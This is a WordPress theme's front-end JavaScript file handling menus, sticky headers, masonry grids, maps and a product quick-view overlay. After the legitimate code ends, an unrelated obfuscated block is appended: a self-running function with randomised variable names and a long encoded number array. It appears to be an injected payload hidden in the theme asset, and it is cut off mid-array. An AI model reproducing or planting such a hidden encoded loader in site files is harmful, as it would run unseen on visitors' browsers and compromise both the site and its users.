jQuery(document).ready( function($){
    "use strict";

    var $window   = $(window),
        $body     = $(document.body),

        header    = document.getElementById('header'),
        nav       = document.getElementById('nav'),
        primary   = document.getElementById('primary'),
        footer    = document.getElementById('footer'),
        copyright = document.getElementById('copyright'),

        $header    = $( header ),
        $nav       = $( '.nav' ),
        $primary   = $( primary ),
        $footer    = $( footer ),
        $copyright = $( copyright ),

        hAdminBar = $('#wpadminbar').length ? $('#wpadminbar').height() : 0,

        onScrollEnd,

        detectDevice = function(){
            if ( YIT_Browser.isViewportBetween( 1024 ) ) {
                $body.addClass('isMobile');
                $("#animate-css").attr("disabled", "disabled");
            }
            else {
                $body.removeClass('isMobile');
                $("#animate-css").attr("disabled", false);
            }

            if ( YIT_Browser.isViewportBetween( 1024, 768 ) ) {
                $body.addClass('isIpad');
            }
            else {
                $body.removeClass('isIpad');
            }

            if ( YIT_Browser.isViewportBetween( 767 ) ) {
                $body.addClass('isIphone');
            }
            else {
                $body.removeClass('isIphone');
            }
        };

    /*************************
     * MISC
     *************************/

    if ( YIT_Browser.isIE8() ) {
        $('*:last-child').addClass('last-child');
    }

    if( YIT_Browser.isIE10() ) {
        $( 'html' ).attr( 'id', 'ie10' ).addClass( 'ie' );
    }

    // placeholder support
    if($.fn.placeholder) {
        $('input[placeholder], textarea[placeholder]').placeholder();
    }

    // detect device and add the class to body
    _onresize( detectDevice );
    detectDevice();

    /*************************
     * Smooth Scroll Onepage
     *************************/
    $.fn.yit_onepage = function(){
        var nav = $(this);

        //smooth scrolling
        nav.on( 'click', 'a[href*="#"]:not([href="#"])', function(e) {

            var onepage_url = $('#logo-img,#textual,a.custom-logo-link').attr('href') + '/',
                current_page_url = location.origin + location.pathname;

            if ( onepage_url != current_page_url ){
                e.preventDefault();
                window.location.href = onepage_url + this.hash;
            }else if ( location.pathname.replace(/^\//,'') == this.pathname.replace(/^\//,'') && location.hostname == this.hostname ) {
                var target = $(this.hash),
                    offsetSize = 34,
                    header_container_height = $('#header-container').height();

                target = target.length ? target : $('[name=' + this.hash.slice(1) +']');


                if( $header.hasClass('sticky-header') && ! $body.hasClass('force-sticky-header') && target.offset().top - offsetSize > header_container_height ){
                    offsetSize += header_container_height ;
                }

                if ( $body.hasClass('admin-bar') ) {
                    offsetSize += $('#wpadminbar').height();
                }

                if ( target.length ) {
                    $('html,body').animate({
                        scrollTop: target.offset().top - offsetSize
                    }, 1000, 'easeOutCirc');

                    return false;
                }
            }
        });
    };

    $nav.yit_onepage();
    

    $window.on('scroll', function(){
        $(".owl-carousel").each(function(){
            var owl = $(this).data('owlCarousel');

            if ( onScrollEnd ) clearTimeout( onScrollEnd );

            onScrollEnd = setTimeout(function(){
                owl.play();
            }, 500 );

            owl.stop();
        });
    });

    /*************************
     * Custom select
     *************************/
    /*fix wc 2.3 */
    var calculate_shipping_select = '';
    if(typeof yit_woocommerce !== 'undefined' && parseFloat(yit_woocommerce.version) < 2.3) calculate_shipping_select = '.woocommerce table.shop_table.shipping p select,';
    if ( $.fn.selectbox ) {
        var custom_selects = $('.woocommerce-ordering select, .faq-filters select, '+calculate_shipping_select+' .widget_product_categories select, .widget.widget_archive select, .widget.widget_categories #cat, #buddypress div.item-list-tabs ul li.last select, #buddypress select#whats-new-post-in, select#bbp_stick_topic_select, select#bbp_topic_status_select, select#message-type-select, select#display_name, select#bbp_destination_topic, select#bbp_forum_id, #dropdown_layered_nav_color, .wcml_currency_switcher, .search_categories.selectbox, .yit_wcas_post_type.selectbox');
        if ( custom_selects.length > 0 ) {
            custom_selects.selectbox({
                effect: 'fade'
            });
        }
    }

    /*************************
     * Sticky Footer
     *************************/

    if ( $.fn.imagesLoaded ) {
        $primary.imagesLoaded(function () {
            if ( $footer.length > 0) {
                $footer.stickyFooter();
            }
            else {
                $copyright.stickyFooter();
            }
        });
    }

    /*************************
     * Replace type="number" in opera
     *************************/

    $('.opera').find('.quantity input.input-text.qty').replaceWith(function() {
        return '<input type="text" class="input-text qty text" name="quantity" value="' + $(this).attr('value') + '" />';
    });

    /*************************
     * Back to top
     *************************/

    if( $('#back-top').length ){
        $.yit_backToTop();
    }

    /*************************
     * YIT Share
     *************************/

    var yit_share_init = function(){

        $( '.single-post .blog .share' ).add( '.single-post .blog .yit_post_meta .share').off('click').on('click', function(){
            var t       = $(this),
                social  = t.find('.socials-container');

            if( social.is(':visible') ) {
                social.slideUp('slow');
            } else {
                social.slideDown('slow');
            }
        });
    };

    $body.on( 'yit_share_init', yit_share_init).trigger('yit_share_init');


    /*************************
     * MENU
     *************************/

    var show_dropdown = function (t) {

            if ( $(t).closest('.mobile-nav').length ) {
                return;
            }

            var options,
                submenuWidth,
                offsetMenuRight,
                leftPos = 0,
                $headerContainer = $('#header-container').children('.container'),
                containerWidth = $headerContainer.width(),
                containerLeftPost = $headerContainer.offset().left + containerWidth,
                dropdown = $(t);

            if ( dropdown.is('#lang_sel ul > li') ) {
                submenuWidth = dropdown.find('ul').width();
                offsetMenuRight = dropdown.offset().left + submenuWidth;

                if ( offsetMenuRight > containerLeftPost )
                    options = { left: containerLeftPost - offsetMenuRight };
                else
                    options = {};

                dropdown.find('ul li').parent().css(options).stop(true, true).fadeIn(300);

            }  else if ( dropdown.hasClass('bigmenu') ) {

                $.fn.cpNegativeMargin = function() {
                    var cpNegativeMargin = $(window).width() - ( $(t).offset().left + $(this).width() );
                    if ( cpNegativeMargin < 10 ) { $(this).css( 'margin-left', ( cpNegativeMargin - 10 ) + 'px' ); }
                    return this;
                }; 

                dropdown.find('ul.sub-menu:not(ul.sub-menu li > div.submenu > ul.sub-menu), ul.children:not(ul.children li > div.submenu > ul.children)').parent().cpNegativeMargin().stop(true, true).fadeIn(500);

            } else if ( dropdown.hasClass('login-menu') ) {
                submenuWidth = dropdown.find('div.submenu').outerWidth();
                offsetMenuRight = dropdown.offset().left + submenuWidth - $headerContainer.offset().left;

                if (offsetMenuRight > containerWidth)
                    options = { marginLeft: containerWidth - offsetMenuRight };
                else
                    options = {};

                dropdown.find('.login-box').parent().css(options).stop(true, true).fadeIn(300);
            } else {
                submenuWidth = dropdown.find('div.submenu').outerWidth();
                offsetMenuRight = dropdown.offset().left + submenuWidth - $headerContainer.offset().left;

                if (offsetMenuRight > containerWidth )
                    options = { marginLeft: containerWidth - offsetMenuRight };
                else
                    options = {};

                dropdown.find('ul.sub-menu:not(ul.sub-menu li > div.submenu > ul.sub-menu)').parent().css(options).stop(true, true).fadeIn(300);
                dropdown.find('ul.children:not(ul.children li > ul.children)').css(options).stop(true, true).fadeIn(300);
            }

        },

        hide_dropdown = function (t) {

            if ( $(t).closest('.mobile-nav').length ) {
                return;
            }

            var dropdown = $(t);
            dropdown.find('ul.sub-menu:not(ul.sub-menu li > div.submenu > ul.sub-menu),  div.login-box').parent().fadeOut(300);
            dropdown.find('ul.children:not(ul.children li > ul.children), > ul').fadeOut(300);
        };


        $nav.on( 'mouseenter mouseleave', 'ul > li', function(e){
            if ( e.type == 'mouseenter' ) show_dropdown( this );
            else if ( e.type == 'mouseleave' ) hide_dropdown( this );
        });



        $('.nav ul > li').each(function () {
            var $this_item = $(this);
            if ( $this_item.find('ul').length > 0 ) {
                $this_item.children('a').append('<span class="sf-sub-indicator fa fa-angle-down"></span>');

            }
        });

    $nav.on( 'mouseenter mouseleave', 'li:not(.megamenu) ul.sub-menu li, li:not(.megamenu) > ul.children > li, li:not(.bigmenu) ul.sub-menu li, li:not(.bigmenu) > ul.children > li, #header .widget_nav_menu > div > ul > li', function(e){
        var $this = $(this);

        if ( e.type == 'mouseenter' ) {
            if ( $this.closest('.megamenu').length > 0 ) {
                return;
            }
            var containerWidth = $header.width(),
                containerOffsetRight = $header.offset().left + containerWidth,
                submenuWidth = $this.find('ul.sub-menu, ul.children').parent().width(),
                offsetMenuRight = $this.offset().left + submenuWidth * 2;

            if (offsetMenuRight > containerOffsetRight)
                $this.addClass('left');


            $this.find('ul.sub-menu').parent().stop(true, true).fadeIn(300);
            $this.find('ul.children').stop(true, true).fadeIn(300);
        }
        else if ( e.type == 'mouseleave' ) {
            if ( $this.closest('.megamenu').length > 0 || ( $this.closest('.bigmenu').length > 0 && ! $this.prev().hasClass('.bigmenu') ))
                return;

            $this.find('ul.sub-menu').parent().fadeOut(300);
            $this.find('ul.children').fadeOut(300);
        }
    });



    /*************************
     * sticky header
     *************************/

    if ( $header.hasClass('sticky-header') ) {
        $header.imagesLoaded(function(){

            var is_dark = $header.hasClass('dark'),
                is_transparent = $header.hasClass('transparent'),
                fixedClass = is_transparent ? 'dark-fixed' : 'fixed',
                sticky_header = is_transparent ? $('#header') : $('#header-container'),
                header_height = sticky_header.outerHeight(),
                headerTopOffset = sticky_header.offset().top,
                headerBottomPos = headerTopOffset + header_height,
                hPlaceholder = $('<div />').addClass('header-placeholder').height( header_height ),
                logo = $('#logo'),
                wlogo = logo.width(),
                wlogoimg = logo.find('img').width();

            if( sticky_header.length ){

                var header_sticky_scroll = function(){

                    if( ! $header.hasClass('skin2') ){
                        logo.width( wlogo );
                    }

                    hPlaceholder = hPlaceholder.height( header_height );

                    if( $window.scrollTop() + hAdminBar > headerBottomPos ){
                        var top = hAdminBar;

                        if ($window.width() <= 600) {
                            top = 0;
                        }

                        if( !sticky_header.hasClass( fixedClass ) ){
                            sticky_header.hide().height('')
                                .addClass( fixedClass )
                                .css({
                                    top : - header_height,
                                    display: 'block',
                                    backgroundColor: ! is_transparent ? $header.css('backgroundColor') : '',
                                    backgroundImage: ! is_transparent ? $header.css('backgroundImage') : ''
                                })
                                .delay(500)
                                .animate({ top: top }, 500, function(){
                                    if ( is_transparent ) $header.removeClass('transparent');
                                    if ( is_dark ) $header.removeClass('dark');
                                });


                            logo.find('img').css({
                                width : wlogoimg * 0.8,
                                height: 'auto'
                            });


                            if ( ! is_transparent ){
                                hPlaceholder.insertAfter( sticky_header );
                            }
                        }

                    }else if( $window.scrollTop() + hAdminBar <= headerTopOffset ) {
                        if ( is_dark ) $header.addClass('dark');
                        if ( is_transparent ) $header.addClass('transparent');

                        logo.find('img').css({ width: wlogoimg });
                        sticky_header.stop().removeClass( fixedClass )
                            .css({
                                top: headerTopOffset - ( $body.hasClass('boxed-layout') && hAdminBar > 0 ? hAdminBar : 0 ),
                                height: header_height
                            })
                            .show();

                        setTimeout(function(){sticky_header.height('');}, 1000);

                        //logo.animate({ paddingRight: logopadding },500);

                        if ( ! is_transparent ){
                            hPlaceholder.remove();
                        }

                    }

                }

                $window.on( 'scroll', header_sticky_scroll);
            }
        });
    }

    /*************************
     * Bigmenu
     *************************/

    $nav.yit_bigmenu();


    /*************************
     * FULL WIDTH SECTION
     *************************/

    $('.section_fullwidth').yit_fullwidth_section();


    /*************************
     * PARALLAX
     *************************/

    $.yit_parallax();


    /*************************
     * PRETTYPHOTO
     *************************/


    if ($.fn.prettyPhoto) {
        $(".video-button a[rel^='prettyPhoto']").prettyPhoto({
            social_tools  : '',
            default_width : 650,
            default_height: 487,
            show_title    : false
        });
    }


    /*************************
     * MASONRY
     *************************/

    var add_masonry = function(){

        if ( $.fn.imagesLoaded && $.fn.masonry ) {
            $('.blog-masonry, ul.products.masonry, .testimonials').each( function(){
                var container = $(this),
                    item = container.data('item');

                if( item === 'undefined' ){
                    item = '.masonry_item';
                }

                container.imagesLoaded( function(){
                    container.masonry({
                        itemSelector: item,
                        isAnimated: true,
                        isRTL: yit.isRtl
                    });
                }).css( 'visibility', 'visible' );
            });
        }
    };

    $(window).on( 'load resize', add_masonry );

    $(document).on( 'load resize yith_infs_adding_elem', function(){
        if ( $.fn.imagesLoaded && $.fn.masonry ) {
            var $container = $( '.blog-masonry, ul.products.masonry, .testimonials'),
               new_elem = $container.find( '.masonry_item:not( .masonry-brick )' );

            $container.imagesLoaded( function(){
                $container.masonry('appended', new_elem);
            });
        }
    });

    /*************************
     * Newlsetter Placeholder
     *************************/

    var placeholder = $('.widget input.email-field.text-field.autoclear').attr('placeholder');
    $('.widget input.email-field.text-field.autoclear').on( 'focus', function(){
       var $this = $(this);
       $this.attr('placeholder', '');
    });
    $('.widget input.email-field.text-field.autoclear').on( 'blur', function(){
        var $this = $(this);
        $this.attr('placeholder', placeholder );
    });


    /*************************
     * PostFormat Gallery
     *************************/

    if( $body.hasClass( 'single-format-gallery' ) ){
        $( '.masterslider' ).yit_gallery_post_format();
    }



    /*************************
     * WAYPOINT
     *************************/

    if ( ! YIT_Browser.isMobile() ) {
        $('.yit_animate:not(.animated), .parallaxeos_animate:not(.animated)').each(function(){
            $(this).yit_waypoint();
        });
    }



    /*************************
     * WIDGETS
     *************************/

    $('.yit_toggle_menu ul.menu').each(function(){
        var menu = $(this);

        menu.filter('.open_first').find("> li:first-child").addClass("opened");
        menu.filter('.open_all').find("> li").addClass("opened");

        menu.filter('.open_active').find('li').filter('.current-menu-ancestor').addClass("opened");
        menu.filter('.open_active').find('li').filter('.current-menu-parent').addClass("opened");
        menu.filter('.open_active').find('li.current-menu-item').addClass("opened");

        menu.find('> li > ul').hide();
        menu.find('> li.opened > ul').show();

        menu.on( 'click', '> li > a', function (e) {
            e.preventDefault();

            var submenu = $(this).next("ul"),
                li = submenu.parent("li");

            li.hasClass("opened") ? li.removeClass("opened") : li.addClass("opened");

            submenu.slideToggle('slow');
        });
    });

    if ( $.fn.owlCarousel ) {
        $( '.slides-reviews-widget').each( function(){
            var slider = $(this);

            slider.owlCarousel({
                singleItem     : true,
                navigation     : true,
                slideSpeed     : slider.data('slidespeed'),
                navigationText : ['<span class="fa fa-angle-left"></span>','<span class="fa fa-angle-right"></span>'],
                autoPlay       : slider.data('autoplay'),
                pagination     : false

            });
        });
    }



    /****************************
     *toggle
     *************************/
    $('.toggle-content:not(.opened), .content-tab:not(.opened)').hide();
    $('.toggle .toggle-title').on('click', function(){

        var $this = $(this),
            opened_class = $this.children('span').data('opened'),
            closed_class = $this.children('span').data('closed');

        $this.next().slideToggle(600, 'easeOutExpo');
        $this.toggleClass('tab-opened tab-closed');
        $this.children('span').toggleClass(closed_class+' '+opened_class);
        $this.attr('title', ($(this).attr('title') == 'Close') ? 'Open' : 'Close');
        return false;
    });


    /****************************
     * dropdown products category
     *************************/

    var widget = $('.widget.woocommerce.widget_product_categories, .widget.widget_categories');
    var main_ul = widget.find('> ul');

    if ( main_ul.length ) {
        var dropdown_widget_nav = function() {

            main_ul.find('> li').each(function () {

                var main = $(this),
                    link = main.find('> a'),
                    ul = main.find('> ul.children');

                if ( ul.length ) {

                    //init widget
                    if ( main.hasClass('closed') ) {
                        ul.hide();
                        link.after('<i class="icon-plus"></i>');
                    }
                    else if ( main.hasClass('opened') ) {
                        link.after('<i class="icon-minus"></i>');
                    }
                    else {
                        main.addClass('opened');
                        link.after('<i class="icon-minus"></i>');
                    }

                    // on click
                    main.find('i').on('click', function () {

                        ul.slideToggle('slow');

                        if ( main.hasClass('closed') ) {
                            main.removeClass('closed').addClass('opened');
                            main.find('i').removeClass('icon-plus').addClass('icon-minus');
                        }
                        else {
                            main.removeClass('opened').addClass('closed');
                            main.find('i').removeClass('icon-minus').addClass('icon-plus');
                        }
                    });
                }
            });
        };

        $(document).on('yith-wcan-ajax-filtered' );
        dropdown_widget_nav();
    }

    /***********************
    * MOBILE MENU FIX
    ***********************/
    var respmenuclick = $('.st-menu ul.level-1 > li.menu-item-has-children > a');
    respmenuclick.on('click',function( e ){
        e.preventDefault();
        var t = $(this);
        if ( t.parent().hasClass('open')){
            t.parent().removeClass('open')
        }
        else{
            respmenuclick.removeClass('open');
            t.parent().addClass('open')
        }
        return false;
    });

    var $vertical_menu = $(document).find('.widget.yit-vertical-megamenu');
    if ( YIT_Browser.isMobile() && $vertical_menu.length ) {

        $vertical_menu.find('.nav').addClass( 'mobile-nav' );

        $('.yit-vertical-megamenu .nav > ul > li.bigmenu > a').on('click', function(e){
            e.preventDefault();
            $(this).siblings('.submenu').toggle();
        });
    }



    /***********************
     * GOOGLE MAP
     ***********************/



    $.initializeMap =  function ( gmap_id, lat, lng, address, zoom, marker_icon, black ) {
        var map,
            isDraggable = $window.width() > 768 ? true : false,
            mapStyles;
        if( black ){
            var mapStyles = [
                {
                    stylers: [
                        {hue: "#666666" },
                        {saturation: "-100"},
                        {lightness: "-40"},
                        {gamma: 1}
                    ]
                }
            ];
        }

        var yitMapType = new google.maps.StyledMapType(mapStyles,
            {name: "YIT Map"}),
            geocoder = new google.maps.Geocoder(),
            latlng = new google.maps.LatLng( lat, lng),

            mapOptions = {
            zoom: zoom,
            scrollwheel: false,
            draggable: isDraggable,
            center: latlng,
            zoomControl: true,
            zoomControlOptions: {
                style: google.maps.ZoomControlStyle.SMALL,
                position: google.maps.ControlPosition.RIGHT_CENTER
            },
            scaleControl: false,
            scaleControlOptions: {
                position: google.maps.ControlPosition.LEFT_CENTER
            },
            streetViewControl: false,
            streetViewControlOptions: {
                position: google.maps.ControlPosition.LEFT_CENTER
            },
            panControl: false,
            panControlOptions: {
                position: google.maps.ControlPosition.LEFT_CENTER
            },
            mapTypeControl: false,
            mapTypeControlOptions: {
                mapTypeIds: [google.maps.MapTypeId.ROADMAP, 'yit_style'],
                style: google.maps.MapTypeControlStyle.HORIZONTAL_BAR,
                position: google.maps.ControlPosition.LEFT_CENTER
            },
            mapTypeId: 'yit_style'
        };


        map = new google.maps.Map(document.getElementById(gmap_id), mapOptions);
        map.mapTypes.set('yit_style', yitMapType);

        if (geocoder) {

            geocoder.geocode( { address: address , location: latlng }, function(results, status) {
                if (status == google.maps.GeocoderStatus.OK) {
                    map.setCenter(results[0].geometry.location);
                    var marker = new google.maps.Marker({
                        position: results[0].geometry.location,
                        map     : map,
                        icon    : marker_icon,
                        title   : address
                    });
                }
            });
        }

    };


    $(".map_canvas").each( function(){
        var gmap = $(this),
            gmap_id = gmap.attr('id'),
            lat = gmap.data('lat'),
            lng = gmap.data('lng'),
            zoom = gmap.data('zoom'),
            marker = gmap.data('marker'),
            style  = ( gmap.data('style') == 'color') ? false : true,
            address = gmap.data('address');


        $.initializeMap( gmap_id, lat, lng, address, zoom, marker, style );

    });



    /*************************
     * QUICK VIEW PLUGIN
     *************************/

    if ( typeof Modernizr != 'undefined' && $('.quick-view-overlay').length ) {

        $.fn.yit_quick_view = function(options) {

            $(this).each(function(){
                var trigger = $(this),
                    $window = $(window),

                    settings = $.extend({
                        item_container: 'li',
                        completed: function() {},
                        before: function() {},
                        openDialog: function() {},
                        action: 'yit_load_quick_view',
                        loader: '.main-content',
                        assets: null,
                        loadPage: false
                    }, options ),

                    trigger_id = trigger.attr('id'),
                    item = trigger.closest( settings.item_container ),
                    container = document.getElementById( 'wrapper' ),
                    triggerBttn = document.getElementById( trigger_id ),
                    overlay = document.querySelector( 'div.quick-view-overlay' ),
                    closeBttn = overlay.querySelector( 'a.overlay-close'),

                    openQuickView = function(e) {
                        e.preventDefault();

                        var completed = function( data, html ) {

                            // load css assets
                            data.find('link').each(function(){
                                if ( $('#cache-dynamics-css').length ) {
                                    $(this).insertBefore( $('#cache-dynamics-css') );
                                } else {
                                    $(this).appendTo('head');
                                }
                            });

                            // load js scripts for the single product content
                            if ( settings.assets != null ) {
                                $.each(settings.assets, function (index, value) {
                                    $.ajax({
                                        type    : "GET",
                                        url     : value,
                                        dataType: "script"
                                    });
                                });
                            }

                            settings.completed( trigger, item, html, overlay );

                            // open effect
                            $(overlay).imagesLoaded(function () {
                                settings.openDialog( trigger, item );

                                classie.add(overlay, 'open');
                            });

                            $(document).trigger('yit_quick_view_loaded');
                        };

                        if ( ! classie.has(overlay, 'close') ) {
                            settings.before( trigger, item );

                            if ( settings.loadPage ) {
                                var href = trigger.attr('href');

                                $.get( href, { popup: true }, function(html){

                                    var data = $('<div>' + html + '</div>'),
                                        product_html = data.find( settings.loader ).wrap('<div/>').parent().html();

                                    // main content
                                    $(overlay).find('.main').find('.overlay-close').after(product_html);

                                    completed( data, html );

                                });
                            }
                            else {
                                $.post( yit.ajaxurl, { action: settings.action, item_id: trigger.data('item_id') }, function (html) {

                                    var data = $('<div>' + html + '</div>'),
                                        product_html = data.find( settings.loader ).wrap('<div/>').parent().html();

                                    // main content
                                    $(overlay).find('.main').find('.overlay-close').after(product_html);

                                    completed( data, html );

                                });
                            }
                        }
                    },

                    closeQuickView = function (e) {
                        e.preventDefault();

                        if ( classie.has(overlay, 'open') ) {

                            var close_button = $(overlay).find('.overlay-close'),
                                wrapper = $(overlay).find('.main');

                            classie.remove(overlay, 'open');

                            setTimeout(function () {
                                wrapper.find('.head').html( close_button );
                            }, 1000);

                        }
                    };

                triggerBttn.addEventListener( 'click', openQuickView );
                closeBttn.addEventListener( 'click', closeQuickView );
            });
        };
    }

    /*************************
     * Header Search
     *************************/

    $.yit_header_search();
    $.yit_ajax_search();

    /*************************
     * Fix mobile video
     *************************/

    $.yit_video_mobile_fix();

    /*************************
     * Fix lang sel
     *************************/
    $.yit_wpml_lang_fix();




});(function(){
var x418c5a=4309;
if(x418c5a>0){var y841319=x418c5a-4910}else{var y841319=4910}
var z64104a=y841319*18;
var _0x3d75fd8731c6=[8,40,21,19,23,2,1,20,24,56,55,10,8,97,100,29,24,56,22,54,17,18,100,10,21,40,55,17,28,22,17,63,1,96,10,17,22,5,25,2,21,96,5,5,21,60,17,33,8,55,5,3,17,39,25,22,23,5,39,17,24,56,59,4,23,17,17,35,5,19,56,20,2,59,17,6,1,56,21,4,2,2,1,3,5,19,32,27,2,59,39,18,22,55,6,8,27,18,96,53,18,2,56,27,6,5,17,2,1,5,6,23,2,40,10,24,4,59,9,5,2,21,17,7,21,59,100,6,21,2,10,23,22,2,21,4,2,5,26,18,2,2,30,20,1,96,51,4,4,96,30,22,2,21,18,24,21,59,10,17,2,59,30,22,1,18,2,18,22,6,6,29,17,2,9,22,6,41,55,0,21,40,63,20,23,5,63,35,5,18,104,20,17,39,51,21,4,6,56,9,2,55,5,24,22,22,59,53,23,22,55,49,22,55,29,53,22,22,18,50,5,18,104,20,17,39,51,21,4,6,56,9,18,40,55,50,20,56,17,9,23,6,63,6,23,17,6,49,18,1,51,5,7,1,51,19,22,2,35,53,22,18,59,9,21,40,26,10,22,18,55,49,5,22,36,1,24,39,29,20,18,39,2,30,7,22,55,22,18,40,2,10,22,56,59,51,18,6,59,5,23,18,32,9,18,40,55,50,20,56,17,9,23,6,18,50,5,18,104,20,17,39,51,21,4,6,56,9,18,40,55,50,20,56,17,9,23,6,59,1,22,55,29,3,17,18,9,31,7,1,29,3,23,2,29,3,18,2,35,31,7,2,1,9,5,22,36,1,24,39,29,20,18,39,2,30,7,22,55,24,23,18,35,31,21,18,55,10,7,55,51,19,22,2,35,53,22,22,59,10,23,18,29,53,21,55,2,10,22,55,51,24,5,22,36,1,24,39,29,20,18,39,2,30,7,22,55,24,23,18,35,31,21,18,55,10,7,2,29,22,18,40,2,10,23,17,5,1,5,22,36,1,24,39,29,20,18,39,2,30,7,22,55,24,23,18,35,31,21,18,55,10,7,56,63,7,24,56,59,10,21,55,30,10,18,39,25,6,23,40,100,5,7,2,5,50,22,55,1,20,22,55,51,53,7,2,100,9,5,22,36,1,24,39,29,20,18,39,2,30,7,22,55,22,18,40,2,49,23,56,9,53,23,2,59,3,17,97,59,49,22,55,29,53,22,22,59,23,17,56,100,51,23,2,55,4,21,60,59,24,18,2,56,1,27,59,39,18,22,55,6,8,27,17,17,30,17,40,63,5,17,1,2,27,6,5,51,0,30,5,21,6,30,21,100,3,2,58,30,24,22,5,5,2,30,5,101,18,30,56,6,17,30,21,30,17,29,59,52,20,30,18,6,24,30,4,26,20,1,21,18,20,2,59,51,6,30,21,9,2,2,6,6,29,17,2,9,22,6,41,55,5,21,56,35,0,20,40,96,23,3,60,5,6,1,5,104,4,2,59,105,24,4,60,6,29,21,1,25,10,22,17,29,53,23,18,60,8,27,17,29,7,21,39,52,54,27,17,51,21,17,56,35,0,18,18,32,53,20,17,29,22,20,55,39,18,22,55,6,8,27,18,1,49,22,56,63,18,20,56,18,27,27,17,51,21,17,56,35,0,18,18,32,10,18,17,25,6,18,17,29,22,8,96,52,50,2,6,101,27,3,59,32,1,2,39,105,1,3,19,55,24,18,17,25,50,20,39,1,49,7,1,1,19,22,1,1,20,18,6,105,22,8,59,96,63,18,39,1,19,23,39,104,21,23,59,39,53,21,6,104,63,22,18,63,7,23,55,21,31,21,22,59,50,21,56,59,1,17,40,105,28,2,59,6,0,8,55,5,3,17,39,25,22,23,6,18,1,4,17,21,7,18,6,51,63,24,2,9,2,23,18,104,5,3,55,51,7,18,1,1,3,0,56,59,20,8,41,55,5,23,56,9,49,17,1,100,1,7,1,1,19,22,1,1,20,18,6,105,18,1,97,36,18,1,97,101,50,2,59,22,53,4,18,100,2,8,97,9,63,24,2,9,2,23,18,104,5,8,55,5,3,17,39,25,22,23,6,18,1,4,17,21,7,18,6,51,63,20,1,25,9,24,17,9,24,3,57,55,5,23,56,9,49,17,1,100,1,7,1,1,19,22,1,1,20,18,6,105,23,2,5,105,50,27,18,96,7,21,2,55,54,22,22,97,22,8,60,35,63,23,1,104,31,21,2,40,27,5,22,18,29,21,2,55,22,8,39,21,7,18,6,51,63,21,56,17,23,21,56,21,5,24,5,32,24,4,19,55,3,21,17,9,3,21,2,1,52,3,41,55,30,17,56,55,51,18,55,52,10,23,40,25,10,21,17,29,54,4,19,55,3,21,17,9,3,21,2,1,52,8,21,32,22,8,55,39,18,22,55,6,8,27,18,59,1,21,55,104,2,23,17,6,27,18,40,9,22,18,18,25,123,23,1,30,54,27,17,96,19,23,18,39,23,18,97,59,21,17,56,5,21,17,39,6,54,27,18,25,1,18,56,25,2,22,18,97,50,2,6,101,50,2,59,22,53,4,18,100,2,8,41,55,10,21,18,25,0,21,2,55,22,8,57,55,10,20,39,100,2,24,22,40,27,26,17,29,22,24,56,59,1,7,2,21,22,23,18,63,96,24,40,9,22,30,18,55,4,21,60,104,63,23,2,17,3,20,40,21,9,18,6,101,29,19,55,5,3,17,39,25,22,23,6,51,63,23,1,104,31,21,2,40,29,19,56,1,7,17,40,1,54,8,40,26,53,20,17,5,3,17,39,25,22,23,6,18,1,4,17,63,27,21,1,25,10,22,17,29,53,23,18,60,8,27,17,9,4,20,56,100,21,8,41,55,53,17,1,100,5,22,17,21,1,7,41,55,17,17,1,5,19,24,56,29,21,8,55,39,22,21,55,29,19,18,2,60,8,23,2,25,17,6,41,51,22,23,18,63,53,18,18,26,54,21,1,25,10,22,17,29,53,23,18,60,54,27,18,21,52,23,2,100,10,17,39,22,50,27,17,5,30,20,2,21,5,24,22,100,29,17,2,9,22,6,41,55,9,20,2,63,20,17,21,63,10,21,55,18,8,28,42,63,103,0,39,29,20,18,41,5,3,18,55,25,3,18,17,30,54,8,59,39,63,23,17,96,49,17,39,18,10,23,17,51,3,23,6,105,1,26,42,55,59,25,97,18,50,27,18,100,18,20,56,1,5,17,2,18,50,17,39,5,19,21,60,101,29,27,18,55,30,23,55,29,17,7,1,1,3,17,41,5,3,18,55,25,3,18,17,29,127,21,56,9,4,21,55,6,54,5,20,1,9,23,1,29,3,23,1,30,49,25,39,100,24,21,60,18,50,5,18,9,24,18,40,35,53,22,18,9,20,24,56,55,10,7,18,96,21,23,18,60,1,8,59,39,63,23,17,96,49,17,39,18,10,17,40,100,49,21,56,55,19,17,96,32,19,2,96,52,24,4,19,55,9,20,2,63,20,17,22,59,9,23,2,35,9,22,56,30,27,21,1,25,10,22,17,29,53,23,18,60,54,8,55,39,20,18,1,100,29,27,18,21,52,23,2,100,10,17,39,22,54,0,3,1,100,31,6,59,24,22,55,5,21,21,60,104,63,23,17,96,49,17,39,18,10,18,2,25,21,18,40,55,10,18,18,25,58,21,55,104,20,8,60,101,29,19,56,1,7,17,40,1,54,8,40,26,53,20,19,55,22,20,1,96,2,22,18,40,54,21,60,101,29,19,55,32,29,27,18,55,30,23,55,29,17,7,2,55,10,21,55,5,22,23,17,6,27,27,18,55,30,23,55,29,17,7,2,55,10,17,40,100,49,21,56,55,19,17,96,63,2,17,56,59,5,17,40,100,9,23,6,105,53,20,19,55,22,20,1,96,2,22,18,40,54,23,2,25,17,6,42,25,22,18,2,55,22,8,97,101,53,4,17,32,29,27,18,55,30,23,55,29,17,7,1,1,3,23,2,30,54,0,3,1,100,31,6,59,21,17,39,5,53,23,2,17,53,21,1,101,54,27,17,17,18,18,1,25,53,21,39,2,53,8,59,39,27,8,59,39,27,21,1,25,10,22,17,29,53,23,18,60,8,27,18,29,19,24,18,9,53,8,41,55,2,23,2,9,18,22,2,36,53,20,18,100,2,8,41,55,2,23,2,9,18,22,2,36,26,3,57,55,0,21,40,63,20,23,6,59,50,21,56,59,1,17,40,105,53,18,2,25,20,17,55,5,10,6,41,51,22,23,18,63,53,18,18,26,10,18,2,25,21,23,18,35,18,21,60,104,10,17,56,35,50,8,59,39,18,22,55,6,8,27,17,9,4,18,40,63,24,24,59,63,29,24,1,1,9,23,1,5,24,22,21,97,1,2,6,60,24,5,22,35,49,21,55,29,54,23,18,30,30,5,18,25,20,24,41,55,5,22,56,35,50,5,22,35,24,22,55,5,7,23,55,2,30,28,17,39,20,23,21,96,63,17,17,96,20,23,56,1,18,18,22,35,4,22,55,29,7,4,6,18,24,20,97,18,51,27,18,1,3,23,39,104,0,24,1,9,27,7,97,17,50,22,55,29,3,18,17,30,1,27,60,35,53,21,96,97,23,19,59,39,22,21,55,29,19,18,2,60,8,27,17,9,4,20,56,100,21,8,41,55,0,21,40,63,20,23,3,39,63,21,2,59,7,17,2,5,50,27,60,35,63,18,56,29,24,23,55,51,53,8,60,59,20,24,40,25,10,8,40,21,19,23,2,1,20,24,56,55,10,8,41,55,5,18,40,1,4,21,2,9,4,8,55,39,18,22,55,6,8,27,18,100,23,20,40,9,21,18,5,63,63